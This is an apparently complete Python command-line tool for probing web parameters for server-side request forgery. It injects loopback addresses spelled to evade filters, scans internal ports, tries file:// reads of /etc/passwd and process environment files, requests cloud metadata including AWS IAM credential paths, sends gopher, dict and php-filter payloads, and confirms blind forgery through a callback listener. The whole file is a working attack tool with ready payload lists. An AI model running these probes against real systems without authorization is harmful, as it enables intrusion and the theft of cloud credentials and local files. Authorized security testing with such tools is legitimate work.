#!/usr/bin/env python3
import argparse
import http.server
import json
import re
import secrets
import socket
import ssl
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

REFUSED = re.compile(r"refused|econnrefused|connection_reset|reset by peer|errno 111|errno 10061", re.I)
TIMEOUT = re.compile(r"timed? ?out|timeout|etimedout|errno 110|errno 10060|unreachable|no route", re.I)
BLOCKED = re.compile(r"not allowed|invalid url|invalid uri|url is not|blocked|forbidden|denied|whitelist|allowlist|allow list|unsupported (?:url|scheme|protocol)|scheme must|host is not", re.I)
ERRORISH = re.compile(r"\b(?:error|exception|failed|invalid|unknown|cannot|unable|traceback)\b", re.I)
LOOPS = [("loop-ipv4", "http://127.0.0.1/"), ("loop-localhost", "http://localhost/"), ("loop-short", "http://127.1/"), ("loop-ipv6", "http://[::1]/"),
         ("loop-decimal", "http://2130706433/"), ("loop-hex", "http://0x7f000001/"), ("loop-zero", "http://0.0.0.0/"), ("loop-octal", "http://0177.0.0.1/"),
         ("loop-dot", "http://127.0.0.1./"), ("loop-service", "http://127.0.0.1:80/")]
FILES = [("passwd", "file:///etc/passwd", re.compile(r"root:[x*]?:0:0")),
         ("hosts", "file:///etc/hosts", re.compile(r"127\.0\.0\.1.{1,8}localhost")),
         ("environ", "file:///proc/self/environ", re.compile(r"PATH=|HOSTNAME=")),
         ("win-ini", "file:///c:/windows/win.ini", re.compile(r"\[(?:fonts|extensions)\]", re.I))]
METADATA = [("aws", "http://169.254.169.254/latest/meta-data/", re.compile(r"ami-id|instance-id|security-groups|iam/security-credentials")),
            ("aws-credentials", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", re.compile(r"AccessKeyId|SecretAccessKey")),
            ("gcp", "http://metadata.google.internal/computeMetadata/v1/instance/", re.compile(r"\b(?:hostname|machine-type|zone|disks)\b")),
            ("azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", re.compile(r'"vmId"|"subscriptionId"|azEnvironment')),
            ("alibaba", "http://100.100.100.200/latest/meta-data/", re.compile(r"instance-id|eipv4")),
            ("oracle", "http://169.254.169.254/opc/v1/instance/", re.compile(r'"displayName"|"availabilityDomain"'))]
SCHEMES = [("gopher-redis", "gopher://127.0.0.1:6379/_PING"), ("dict-redis", "dict://127.0.0.1:6379/"), ("ftp", "ftp://127.0.0.1/"),
           ("php-filter", "php://filter/convert.base64-encode/resource=/etc/passwd")]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def context(verify):
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


def send(method, url, headers, body, timeout, verify):
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=context(verify)))
    request = urllib.request.Request(url, data=body if method != "GET" else None, headers=dict(headers), method=method)
    started = time.time()
    try:
        with opener.open(request, timeout=timeout) as response:
            return response.status, response.read(), time.time() - started
    except urllib.error.HTTPError as error:
        return error.code, error.read(), time.time() - started
    except (urllib.error.URLError, socket.timeout, TimeoutError, OSError) as error:
        return 0, str(error).encode(), time.time() - started


def read_request(path):
    with open(path, encoding="utf-8", errors="replace", newline="") as handle:
        raw = handle.read().replace("\r\n", "\n")
    head, _, body = raw.partition("\n\n")
    lines = head.split("\n")
    method, target = lines[0].split(" ")[:2]
    headers = []
    for line in lines[1:]:
        if ":" in line:
            name, value = line.split(":", 1)
            headers.append((name.strip(), value.strip()))
    host = next((value for name, value in headers if name.lower() == "host"), "")
    scheme = "https" if target.startswith("https://") or host.endswith(":443") else "http"
    url = target if target.startswith("http") else "%s://%s%s" % (scheme, host, target)
    return method.upper(), url, headers, body.rstrip("\n").encode()


def fill(method, url, headers, body, target):
    encoded = urllib.parse.quote(target, safe="")
    url = url.replace("{url}", encoded).replace("{url_form}", urllib.parse.quote_plus(target))
    headers = [(name, value.replace("{url}", encoded)) for name, value in headers]
    text = body.decode("utf-8", errors="replace")
    text = text.replace("{url}", target).replace("{url_form}", urllib.parse.quote_plus(target))
    return method, url, headers, text.replace("{url_json}", json.dumps(target)[1:-1]).encode()


class Listener:
    def __init__(self, port):
        self.hits = []
        handler = type("Handler", (http.server.BaseHTTPRequestHandler,), {
            "do_GET": lambda self: (self.hits.append(self.path), self.send_response(200), self.end_headers(), self.wfile.write(b"ok")),
            "log_message": lambda self, fmt, *args: None})
        handler.hits = self.hits
        self.server = http.server.ThreadingHTTPServer(("0.0.0.0", port), handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()


def local_ip(host):
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((host, 80))
        return probe.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        probe.close()


parser = argparse.ArgumentParser(description="Probe a URL parameter for server-side request forgery: loopback and filter-bypass spellings, internal ports, local files "
                                             "through file://, cloud metadata, alternative schemes and an optional callback listener.")
parser.add_argument("--request-file", required=True, help="raw request; {url} marks the injection point ({url} is URL-encoded in the path and raw in the body, "
                                                         "{url_form} form-encodes, {url_json} escapes for JSON)")
parser.add_argument("--ports", default="22,80,443,3306,6379,8080,9000", help="internal ports tested on 127.0.0.1")
parser.add_argument("--sets", default="loops,ports,files,metadata,schemes", help="comma separated sets to run")
parser.add_argument("--listen", type=int, help="port for a callback listener started by this script; adds the set 'callback'")
parser.add_argument("--verify", action="store_true", help="enforce TLS certificate checks")
parser.add_argument("--timeout", type=float, default=15)
parser.add_argument("--delay", type=float, default=0.2, help="seconds between requests")
parser.add_argument("--json", action="store_true", help="print the report as JSON")
args = parser.parse_args()

method, url, headers, body = read_request(args.request_file)
if "{url}" not in url and not any("{url}" in value for _, value in headers) and b"{url}" not in body:
    print("ssrf_probe: the request has no {url} placeholder")
    sys.exit(2)
sets = set(item for item in args.sets.split(",") if item)
report = {"target": url, "results": [], "findings": [], "filter_bypass": []}
base_status, base_text, base_elapsed = send(*fill(method, url, headers, body, "http://example.invalid/"), timeout=args.timeout, verify=args.verify)
if not base_text:
    print("ssrf_probe: the baseline request failed: %s" % base_status)
    sys.exit(2)


def classify(status, text, elapsed):
    decoded = text.decode("utf-8", errors="replace")
    if REFUSED.search(decoded):
        return "refused", decoded
    if TIMEOUT.search(decoded) or (status == 0 and elapsed >= args.timeout):
        return "timeout", decoded
    if BLOCKED.search(decoded) or (status >= 400 and status != base_status):
        return "blocked", decoded
    if text == base_text:
        return "unchanged", decoded
    if ERRORISH.search(decoded):
        return "error", decoded
    return "fetched", decoded


def probe(group, name, target, expected=None):
    time.sleep(args.delay)
    status, text, elapsed = send(*fill(method, url, headers, body, target), timeout=args.timeout, verify=args.verify)
    verdict, decoded = classify(status, text, elapsed)
    entry = {"group": group, "probe": name, "url": target, "status": status, "ms": int(elapsed * 1000), "verdict": verdict,
             "snippet": decoded[:240]}
    if expected is not None:
        match = expected.search(decoded)
        entry["evidence"] = match.group(0) if match else ""
        if match:
            entry["verdict"] = "exposed"
    report["results"].append(entry)
    return entry, decoded


if "loops" in sets:
    attempted, blocked = [], []
    for name, target in LOOPS:
        entry, _ = probe("loopback", name, target)
        (blocked if entry["verdict"] == "blocked" else attempted if entry["verdict"] in ("fetched", "refused", "timeout") else []).append(name)
    if attempted:
        report["findings"].append("the server connects to its own address (internal request made through %s)" % ", ".join(attempted))
    if "loop-ipv4" in blocked and len(attempted) > 0:
        report["filter_bypass"] = attempted
        report["findings"].append("loopback filter bypass: 127.0.0.1 is blocked but %s pass" % ", ".join(attempted))
    elif blocked and not attempted:
        report["findings"].append("loopback spellings blocked (%s); the parameter may still allow external hosts" % ", ".join(blocked))
if "ports" in sets:
    for port in [item for item in args.ports.split(",") if item.strip().isdigit()]:
        entry, _ = probe("port", "127.0.0.1:" + port.strip(), "http://127.0.0.1:%s/" % port.strip())
        if entry["verdict"] in ("fetched", "timeout"):
            report["findings"].append("internal port %s answers through the server (%s, %dms)" % (port.strip(), entry["verdict"], entry["ms"]))
if "files" in sets:
    for name, target, expected in FILES:
        entry, _ = probe("file", name, target, expected)
        if entry["verdict"] == "exposed":
            report["findings"].append("local file read through file:// (%s): %s" % (target, entry["evidence"]))
if "metadata" in sets:
    for name, target, expected in METADATA:
        entry, _ = probe("metadata", name, target, expected)
        if entry["verdict"] == "exposed":
            report["findings"].append("cloud metadata exposed (%s): %s" % (name, entry["evidence"]))
if "schemes" in sets:
    for name, target in SCHEMES:
        entry, _ = probe("scheme", name, target)
        if entry["verdict"] == "fetched":
            report["findings"].append("scheme accepted: %s" % target)
if "callback" in sets and args.listen:
    listener = Listener(args.listen)
    nonce = secrets.token_hex(5)
    target = "http://%s:%d/ssrf-%s" % (local_ip(urllib.parse.urlsplit(url).hostname or "127.0.0.1"), args.listen, nonce)
    probe("callback", "callback", target)
    deadline = time.time() + 6
    while time.time() < deadline and not listener.hits:
        time.sleep(0.3)
    listener.close()
    report["callback_url"] = target
    report["results"][-1]["hit"] = bool(listener.hits)
    if listener.hits:
        report["findings"].append("blind request forgery confirmed: the server fetched %s" % target)
    else:
        report["results"][-1]["verdict"] = "no callback"
if not report["findings"]:
    report["findings"].append("no server-side request observed with %d probes" % len(report["results"]))

if args.json:
    print(json.dumps(report, indent=2))
else:
    print("ssrf probe: %s (baseline %s)" % (url, base_status))
    for entry in report["results"]:
        print("  %-10s %-16s %-12s %6sms %s %s" % (entry["group"], entry["probe"], entry["verdict"], entry["ms"], entry["status"],
                                                     entry.get("evidence") or entry["snippet"][:110].replace("\n", " ")))
    print("findings:")
    for finding in report["findings"]:
        print("  - %s" % finding)
